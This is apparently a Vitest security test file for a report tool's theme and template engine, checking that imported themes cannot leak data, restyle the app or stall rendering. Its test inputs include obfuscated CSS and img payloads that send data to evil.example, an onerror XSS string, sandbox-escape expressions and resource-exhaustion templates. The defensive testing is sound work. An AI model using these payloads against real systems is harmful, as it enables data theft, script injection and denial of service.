// @vitest-environment happy-dom
import { describe, expect, it } from "vitest";
import { createSSRApp, h, type VNodeChild } from "vue";
import { renderToString } from "vue/server-renderer";
import { SAMPLE_DOCUMENT, SAMPLE_META, SAMPLE_REPORT_DATA, THEME_CODE_FORMAT, defaultMeta, parseThemeTokens, type DocNode, type ThemeCode } from "@flawtrail/core";
import { BUILTIN_COMPONENTS, DocumentBody, DocumentRoot, checkThemeCode, createRenderContext, reportComponents, type RenderContext } from "../src/index";
import { compileCustomTemplate, sanitizeComponentCss } from "../src/custom/index";
import { sanitizeStyle } from "../src/custom/css";
import { wordFile } from "../src/docx";
import { compileCssTemplate } from "../src/theme/css-template";
import { pageTemplates, renderThemeDocument, themeCodeCss } from "../src/theme/engine";
import { stopwatch } from "../../core/test/worked";

// Attacks on the template engine. Themes can be imported, so their code is
// treated as hostile: it must not run, reach another site, restyle the app
// or hang the server.

const pack = (templates: Record<string, string>, styles = "") => ({ format: THEME_CODE_FORMAT, templates, styles, settings: { groups: [] } }) as ThemeCode;
const context = (code: ThemeCode) => createRenderContext({ tokens: parseThemeTokens({ code }), meta: SAMPLE_META, report: SAMPLE_REPORT_DATA, components: BUILTIN_COMPONENTS });
const ssr = (nodes: () => VNodeChild) => renderToString(createSSRApp({ render: () => h("div", [nodes()]) }));
const page = { index: 1, kind: "body" as const, number: 1, total: 2 };
const header = (template: string) => (pageTemplates(context(pack({ header: template })), SAMPLE_DOCUMENT)("header", page) as HTMLElement[]).map((n) => n.outerHTML).join("");
const check = (code: ThemeCode) => checkThemeCode(parseThemeTokens({ code }), BUILTIN_COMPONENTS.map((c) => c.name));
const quick = (ms: number, f: () => void) => {
  const worked = stopwatch();
  f();
  expect(worked()).toBeLessThan(ms);
};

describe("theme and component CSS", () => {
  it.each([
    "a{background:url(https://evil.example/x)}",
    "a{background:url('//evil.example/x')}",
    "a{background:u\\rl(https://evil.example/x)}",
    "a{background:\\75rl(https://evil.example/x)}",
    "a{background:ur/**/l(https://evil.example/x)}",
    "a{background:urexpression(l(https://evil.example/x)}",
    "a{background:u<rl(https://evil.example/x)}",
    'a{background:url("https://evil.example/x',
    "a{background:url( https://evil.example/x",
    'a{background:image-set("https://evil.example/x" 1x)}',
    'a{background:IMAGE-SET(url("data:image/png,)") 1x, "https://evil.example/x" 2x)}',
    'a{background:-webkit-image-set("https://evil.example/x" 1x)}',
    'a{background:src("https://evil.example/x")}',
    "@im/**/port 'https://evil.example/x';",
    "@\\69mport 'https://evil.example/x';",
    "@import url(https://evil.example/x) screen;",
    "@font-face{font-family:x;src:url(https://evil.example/x)}",
    "a{background:url(/api/assets/../auth/evil.example)}",
    "a{background:u)rl(https://evil.example/x)}",
    "@im)port 'https://evil.example/x';",
  ])("loads nothing from elsewhere: %s", (css) => {
    // "ur l(…)" and "75rl(…)" may stay: to a browser they are no url().
    expect(sanitizeComponentCss(css)).not.toMatch(/(?<![\w-])(url|src|(-webkit-)?image-set)\([^)]*evil|@import|@font-face/i);
  });

  it("keeps uploaded and inline images, strings and ordinary rules", () => {
    const css = `.a{background:url("/api/assets/ab-1?pt=x.y");content:"{ } ; url("}.b{mask:url(#m);background:url(data:image/png;base64,AA==)}@media print{.c{position:relative;width:calc(1px + (2px*3))}}`;
    const out = sanitizeComponentCss(css);
    expect(out).toContain('url("/api/assets/ab-1?pt=x.y")');
    expect(out).toContain('content:"{ } ; url("');
    expect(out).toContain('url("#m")');
    expect(out).toContain('url("data:image/png;base64,AA==")');
    expect(out).toContain("@media print{.c{position:relative;width:calc(1px + (2px*3))}}");
    expect(sanitizeComponentCss(out)).toBe(out);
  });

  it("can't close the block around it", () => {
    for (const css of ['a{content:"{"}} body{display:none}', "a{content:'{'}}} body{x:y}", "a{b:url({)}} body{x:y}", "a[x='{']{}} body{x:y}", "a{/*{*/}} body{x:y}", "a{b:(}} body{x:y}", "} } body{x:y}", 'a{content:"\n{"}}} body{x:y}']) {
      const plain = sanitizeComponentCss(css).replace(/"[^"\n]*"|'[^'\n]*'/g, "");
      let depth = 0;
      for (const c of plain) {
        depth += c === "{" ? 1 : c === "}" ? -1 : 0;
        expect(depth, css).toBeGreaterThanOrEqual(0);
      }
      expect(depth, css).toBe(0);
    }
    expect(themeCodeCss(context(pack({}, "a{color:red}")))!.css).toMatch(/^@scope \(\.sk-doc\[data-theme-code="\w+"\]\) \{/);
  });

  it("starts no comment that wasn't there", () => {
    // Dropping what stands between / and * would hide the closing brackets from the browser.
    for (const css of ["a{}/)* { { */ } } body::after{position:fixed}", "a{}//**/* { { */ } } body::after{position:fixed}", "a{}/]}* { */ }} body::after{position:fixed}"]) expect(sanitizeComponentCss(css)).not.toContain("/*");
    expect(sanitizeComponentCss("a{posi)tion:fixed}")).not.toContain("position");
    expect(sanitizeComponentCss(".a/* x */.b{top:0}")).toBe(".a.b{top:0}");
  });

  it("can't float over the app", () => {
    expect(sanitizeComponentCss("a{position : FIXED;color:red}")).toBe("a{position:static;color:red}");
    expect(sanitizeComponentCss("a{--p:fixed;position:var(--p)}")).toBe("a{--p:fixed;position:static}");
    expect(sanitizeComponentCss("a{posi/**/tion:absolute}.position:hover{top:0}")).toContain(".position:hover{top:0}");
    expect(sanitizeStyle([{ position: "fixed", top: 0 }, "position:fixed"])).toEqual([{ position: "static", top: 0 }, "position:static"]);
    // A name that is more than a name.
    expect(sanitizeStyle({ "color:red;position": "fixed", "x:y;inset": 0, " position": "fixed", "--own": "1", "-webkit-hyphens": "auto", borderTop: "0" })).toEqual({ "--own": "1", "-webkit-hyphens": "auto", borderTop: "0" });
  });

  it("stays fast on hostile input", () => {
    for (const s of ["url(", "@font-face{", "image-set(", "/*", "@import ", '"', "((((", "expression  "]) quick(5_000, () => sanitizeComponentCss(s.repeat(500_000 / s.length), 1e6));
    for (const s of [" ", "\n", " as ", " as x "]) quick(5_000, () => compileCssTemplate(`{{#each${s.repeat(200_000 / s.length)}y}}{{/each}}`));
  });
});

describe("templates", () => {
  it("print no address that loads by itself from elsewhere", () => {
    const html = header(`<div class="sk-page-header">
      <img :src="'https://evil.example/?d=' + findings[0].title"><img :src="'//evil.example/' + mode"><img :src="'/\\\\evil.example/' + mode"><img :srcset="'https://evil.example/' + mode + ' 1x'"><img :src="'/api/evil/' + mode">
      <p :style="'background:url(https://evil.example/' + findings[0].title + ')'">x</p><p :style="{ backgroundImage: 'url(https://evil.example/c)' }">x</p>
      <p style="background:url(https://evil.example/d)">x</p>
      <svg><rect :fill="'url(https://evil.example/e)'" mask="url(https://evil.example/f)"/></svg>
      <img src="/api/assets/ok1"></div>`);
    expect(html).not.toContain("evil");
    expect(html).toContain("/api/assets/ok1");
    expect(html.match(/<img/g)).toHaveLength(6);
    expect(compileCustomTemplate('<img src="https://evil.example/x.png">').ok).toBe(false);
    expect(compileCustomTemplate('<img src="//evil.example/x.png">').ok).toBe(false);
    expect(compileCustomTemplate('<img src="/api/engagements">').ok).toBe(false);
    expect(compileCustomTemplate('<a href="https://ok.example">x</a>').ok).toBe(true);
  });

  it("style nothing more by writing it another way", () => {
    for (const style of [`STYLE="position:fixed;background:url(https://evil.example/x)"`, `:Style="'position:fixed;background:url(https://evil.example/x)'"`]) {
      const html = header(`<div class="sk-page-header"><p ${style}>x</p></div>`);
      expect(html).not.toMatch(/fixed|evil/i);
      expect(html).toContain("static");
    }
  });

  it("can't stand in for the page's own globals or hold on to a page a link opens", () => {
    const html = header(`<div class="sk-page-header"><i id="__FLAWTRAIL_READY">x</i><i :name="'__' + 'x'">x</i><a href="https://a.example" target="w">x</a></div>`);
    expect(html).not.toContain("__");
    expect(html).toContain('rel="noopener noreferrer"');
  });

  it.each([
    "''.constructor", "({}).__proto__", "findings['const' + 'ructor']", "findings.map.call", "window", "globalThis.fetch('/')", "[].filter.constructor('x')()", "tokens?.['__pro' + 'to__']",
  ])("reach nothing outside their data: %s", (expr) => {
    const r = compileCustomTemplate(`<p>{{ ${expr} }}</p>`);
    if (r.ok) expect(header(`<div class="sk-page-header">{{ ${expr} }}</div>`)).toMatch(/isn't allowed|cannot read/);
  });

  const twice = "[0]" + ".map(a => [a, a])".repeat(40);
  it.each([
    ["text", `{{ ${twice} }}`],
    ["comparison", `{{ ${twice} == "x" }}`],
    ["arithmetic", `{{ ${twice} * 1 }}`],
    ["string()", `{{ string(${twice}) }}`],
    ["join()", `{{ ${twice}.join("") }}`],
    ["sort()", `{{ [${twice}, ${twice}].sort().length }}`],
    ["flatMap()", `{{ [0]${".flatMap(a => [a, a])".repeat(40)}.length }}`],
    ["upper()", `{{ upper(${twice}) }}`],
    ["a key", `{{ report[${twice}] }}`],
    ["groupBy()", `{{ groupBy(findings, ${twice}).length }}`],
    ["class", `<p :class="${twice}">x</p>`],
    ["style", `<p :style="${twice}">x</p>`],
    ["a component's props", `<callout :title="${twice}" />`],
    ["replaceAll()", `{{ ["aaaaaaaaaa"].map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s)).map(s => s.replaceAll("a", s))[0].length }}`],
    ["code", `<pre v-for="i in 1000"><template v-for="j in 1000"><report-code language="json" :content="string(findings) + string(findings)" /></template></pre>`],
  ])("can't hang the server through %s", (_, body) => {
    quick(8_000, () => check(pack({ header: `<div class="sk-page-header"><template v-for="i in 1000">${body.startsWith("<") ? body : `<p>${body}</p>`}</template></div>` })));
  });

  it.each([["report-page", "class"], ["report-page", "style"], ["report-flow", "class"], ["report-flow", "style"]])("can't hang the server through <%s :%s>", (tag, attribute) => {
    quick(8_000, () => expect(check(pack({ document: `<${tag} :${attribute}="${twice}"></${tag}>` }))[0]?.message).toMatch(/limit/));
  });

  // A quarter of a megabyte, which costs next to nothing to make.
  const long = `["${"x".repeat(1000)}"]${".map(s => s + s)".repeat(8)}`;
  it.each([
    ["copies", `${long}.map(s => "${"y".repeat(1000)}".split("").map(i => upper(s))).length`],
    ["comparisons in a list", `${long}.map(s => [[s + "a"]]${".map(l => l.concat(l))".repeat(16)}.map(l => l.includes(s + "b"))).length`],
    ["comparisons to sort", `${long}.map(s => [s + "a", s + "b"]).map(q => "${"y".repeat(1000)}".split("").flatMap((_, i) => [q[i % 2], q[(i + 1) % 2]]).sort()).length`],
  ])("counts the length of a text: %s", (_, expression) => {
    quick(2_000, () => expect(check(pack({ header: `<p>{{ ${expression} }}</p>` }))[0]?.message).toMatch(/limit/));
  });

  it("stops the check after its time is up, whatever the templates do", () => {
    const slow = `<div><template v-for="i in 1000"><p v-for="j in 1000" v-show="upper(tokens.colors.primary).length + findings.map(f => f.title).join('').length > i">x</p></template></div>`;
    quick(8_000, () => expect(check(pack({ header: slow, footer: slow, background: slow, finding: slow })).length).toBeGreaterThan(0));
  });

  it("reports a flood of mistakes quickly", () => {
    quick(5_000, () => expect(compileCustomTemplate("<a>".repeat(20_000) + "</b>".repeat(16_000), { maxBytes: 1e6 }).ok).toBe(false));
  });
});

describe("helpers for drawing and for what built-in components know", () => {
  const many = { ...SAMPLE_REPORT_DATA, findings: Array.from({ length: 1000 }, (_, i) => ({ ...SAMPLE_REPORT_DATA.findings[i % 4]!, id: `f${i}`, number: i + 1 })) };
  const say = (expression: string, report = SAMPLE_REPORT_DATA) => {
    const code = pack({ header: `<p>{{ ${expression} }}</p>` });
    const ctx = createRenderContext({ tokens: parseThemeTokens({ code }), meta: SAMPLE_META, report, components: BUILTIN_COMPONENTS });
    const text = (pageTemplates(ctx, SAMPLE_DOCUMENT)("header", page) as HTMLElement[]).map((n) => n.textContent).join("");
    if (text.startsWith("Theme template header")) throw new Error(text);
    return text;
  };

  it("read nothing but the report", () => {
    for (const name of ["constructor", "__proto__", "toString", "finding", "finding-details", "attack-paths", "theme-x", ""]) expect(() => say(`builtin("${name}")`), name).toThrow(/has nothing for/);
    for (const props of ['"x"', "[1]", "5"]) expect(() => say(`builtin("metric", ${props})`), props).toThrow(/as an object/);
    for (const key of ["constructor", "__proto__", "prototype"]) expect(() => say(`groupBy(report.findings, "${key}")`), key).toThrow(/isn't allowed/);
    expect(say('groupBy(report.findings, "toString").map(g => g.key + g.items.length)')).toBe(say('[ "" + report.findings.length ]'));
    expect(say('groupBy([{ a: "__proto__" }, { a: "constructor" }], "a").map(g => g.key).join()')).toBe("__proto__,constructor");
    expect(say('severityCounts(["critical", { severity: "__proto__" }, { severity: {} }, null, 7]).map(s => s.count).join()')).toBe("0,0,0,0,0");
  });

  it("give paths that are numbers and letters, whatever goes in", () => {
    for (const odd of ["1e308 * 10", "0 / 0", "-1e308", "1e308", "null", '"5"', "undefined"]) {
      for (let i = 0; i < 6; i++) expect(say(`arc(${Array.from({ length: 6 }, (_, j) => (i === j ? odd : `0.${j + 1}`)).join(", ")})`)).toMatch(/^[-MALZ\d., e+]*$/);
    }
    for (const bad of ['"M0 0"', "{}", "[1]", "true"]) expect(() => say(`arc(0, 0, ${bad}, 0, 1)`), bad).toThrow("arc() expects a number");
    for (const color of ['"url(x)"', "null", '"red; x: y"', "{}"]) expect(say(`[mix(${color}, "#fff", 0.5), onColor(${color}), readable(${color}, "#fff"), contrast(${color}, "#fff")].join("|")`)).not.toMatch(/url|;/);
  });

  it("can't be used to hang a report", () => {
    const list = `"${"x".repeat(1000)}".split("")`;
    const long = `"${"x".repeat(10_000)}"`;
    for (const [name, expression] of Object.entries({
      builtin: `${list}.map(i => builtin("findings-table").findings.length).join()`,
      "builtin with much in it": `${list}.map(i => builtin("chart", { rows: ${list}.map((_, j) => ({ label: ${long}, value: j })) }).total).join()`,
      groupBy: `${list}.map(i => groupBy(report.findings, f => groupBy(report.findings, g => f.ref + g.ref).length).length).join()`,
      severityCounts: `${list}.map(i => ${list}.map(j => severityCounts(report.findings).length)).join()`,
      fitSize: `${list}.map(i => ${list}.map(j => fitSize(${long}, 10, 20, 5))).join()`,
      arc: `${list}.map(i => ${list}.map((_, j) => arc(0, 0, 9, 0, j / 1000, 5))).join()`,
      letters: `${list}.map(i => ${list}.map(j => letters(${long}).length)).join()`,
    })) {
      const worked = stopwatch();
      expect(() => say(expression, many), name).toThrow(/limit/);
      expect(worked(), name).toBeLessThan(8000);
    }
  });
});

describe("report content", () => {
  it("shows uploaded and inline images only", async () => {
    const image = (src: string) => ({ type: "image", attrs: { src } });
    const doc = { type: "doc", content: ["https://evil.example/a.png", "//evil.example/b.png", "/\\evil.example/c.png", "/api/assets/ok1", "data:image/png;base64,AA=="].map(image) };
    const html = await ssr(() => h(DocumentBody, { doc, ctx: context(pack({})) }));
    expect(html).not.toContain("evil");
    expect(html).toContain("/api/assets/ok1");
    expect(html).toContain("data:image/png");
  });

  it("escapes markup in findings a theme prints", async () => {
    const ctx = context(pack({ document: `<report-page><h1>{{ findings[0].title }}</h1><p :title="findings[0].title">x</p></report-page>` }));
    ctx.report.findings[0] = { ...ctx.report.findings[0]!, title: `"><img src=x onerror=alert(1)>` };
    const titles = await ssr(() => renderThemeDocument(ctx, SAMPLE_DOCUMENT));
    expect(titles).not.toContain("<img");
  });
});

describe("findings in the texts of findings", () => {
  const written = (id: string): DocNode => ({ type: "componentBlock", attrs: { name: "finding", props: { id } } });
  const text = (...ids: string[]): DocNode => ({ type: "doc", content: [{ type: "paragraph", content: [{ type: "text", text: "Text " + ids.join() }] }, ...ids.map(written)] });
  const [a] = SAMPLE_REPORT_DATA.findings;
  const finding = (id: string, more: DocNode) => ({ ...a!, id, ref: `REF-${id}`, description: more, impact: null, steps: null, recommendation: null, retest: null, evidence: [] });

  it.each([
    ["itself", [finding("a", text("a"))], 1],
    ["one that has it", [finding("a", text("b")), finding("b", text("a"))], 2],
    ["all the others", Array.from({ length: 9 }, (_, i) => finding(`f${i}`, text(...Array.from({ length: 9 }, (_, j) => `f${j}`)))), 1 + 8 + 8 * 7],
  ])("come to an end: %s", async (_, findings, times) => {
    const report = { ...SAMPLE_REPORT_DATA, findings } as typeof SAMPLE_REPORT_DATA;
    const id = findings[0]!.id;
    const doc: DocNode = { type: "doc", content: [written(id)] };
    const tokens = parseThemeTokens({});
    const html = await ssr(() => h(DocumentBody, { doc, ctx: createRenderContext({ tokens, meta: SAMPLE_META, report, components: BUILTIN_COMPONENTS }) }));
    expect(html.match(/Text /g)).toHaveLength(times);
    expect(html).toContain(`<p class="sk-c-empty">REF-${id} ${a!.title}</p>`);
    await wordFile({ content: doc, meta: defaultMeta(SAMPLE_META), data: report, tokens, components: [], fields: [], versions: [] }, { pictures: async () => new Map() });
  });
});

describe("components of a theme", () => {
  const uses = (...names: string[]): DocNode => ({ type: "doc", content: names.map((name) => ({ type: "componentBlock", attrs: { name, props: { id: "f" } } })) });
  // The text of a finding that uses the theme's components, printed again and again by them.
  const report = { ...SAMPLE_REPORT_DATA, findings: [{ ...SAMPLE_REPORT_DATA.findings[0]!, id: "f", description: uses("theme-heavy", "theme-again", "theme-box", "finding") }] };
  const again = '<report-rich v-for="i in 1000" :content="findings[0].description" />';
  const heavy = `<p v-for="i in 1000">{{ "${"x".repeat(200)}".split("").map(x => x + i).join("") }}</p>`;

  it.each([
    ["theme-box", { box: again, heavy, again }, {}],
    ["finding", { heavy, again }, { finding: again.replace("findings[0]", "finding") }],
  ])("can't hang a report by printing each other: %s", async (name, components, templates) => {
    const code = { ...pack(templates), components: Object.fromEntries(Object.entries(components).map(([k, template]) => [k, { template, css: "" }])) } as ThemeCode;
    const tokens = parseThemeTokens({ code });
    const worked = stopwatch();
    const html = await ssr(() => h(DocumentBody, { doc: uses(name), ctx: createRenderContext({ tokens, meta: SAMPLE_META, report, components: reportComponents(tokens, []) }) }));
    expect(html).toContain("limit");
    await wordFile({ content: uses(name), meta: defaultMeta(SAMPLE_META), data: report, tokens, components: [], fields: [], versions: [] }, { pictures: async () => new Map() }).catch(() => {});
    expect(worked()).toBeLessThan(15_000);
  });

  it("can't restyle what is around them, or load anything", async () => {
    const tokens = parseThemeTokens({ code: { ...pack({}), components: { metric: { template: "<b />", css: "} body { display: none } @import url(https://evil.example/x); .a { background: url(https://evil.example/y); position: fixed }" } } } });
    const html = await ssr(() => h(DocumentRoot, { ctx: createRenderContext({ tokens, report: SAMPLE_REPORT_DATA, components: reportComponents(tokens, []) }) }));
    const css = html.slice(html.indexOf(".sk-doc .sk-custom--metric"));
    expect(css).toContain(".a");
    expect(css).not.toContain("evil");
    expect(css).not.toMatch(/position:\s*fixed/);
    expect(html).toContain("@scope (.sk-doc .sk-custom--metric) {\n:scope:scope {\n  body { display: none }");
  });
});
